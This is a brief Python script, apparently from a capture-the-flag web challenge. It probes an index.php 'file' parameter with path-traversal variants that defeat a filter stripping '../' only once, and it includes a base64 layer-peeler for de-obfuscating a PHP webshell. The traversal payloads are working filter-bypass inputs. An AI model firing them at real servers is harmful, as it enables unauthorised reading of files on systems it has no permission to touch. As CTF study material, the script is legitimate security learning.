#!/usr/bin/env python3
# hello_web：还原 hackme.php 混淆 + 验证双写绕过
import base64
import sys
import urllib.parse

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else 'http://TARGET'

# 1) 双写变体：过滤只删一次 '../'，剩下的拼回仍是 '../'
VARIANTS = ['..././hackme.php', '....//hackme.php', '..%2f..%2f', '..././tips.php']

def probe():
    for v in VARIANTS:
        u = f'{BASE}/index.php?file={v}'
        try:
            r = requests.get(u, timeout=5)
        except Exception as e:
            print('[-]', u, e)
            continue
        print('[+]', u, r.status_code, len(r.text))

# 2) 混淆马还原：两层 base64 + 字符表拼 base64_decode
#    实际题目需要把 hackme.php 的源码贴进来逐层 echo，
#    这里给通用解码器：把源码里的 base64 串依次解，直到出现 <?php
def peel(src: str, rounds: int = 4) -> str:
    cur = src
    for i in range(rounds):
        try:
            cur = base64.b64decode(cur, validate=False).decode('utf-8', 'replace')
            print(f'--- round {i} ---')
            print(cur[:500])
            if '<?php' in cur:
                return cur
        except Exception:
            break
    return cur

if __name__ == '__main__':
    probe()
    if len(sys.argv) > 2:
        print(peel(open(sys.argv[2], encoding='utf-8', errors='replace').read()))
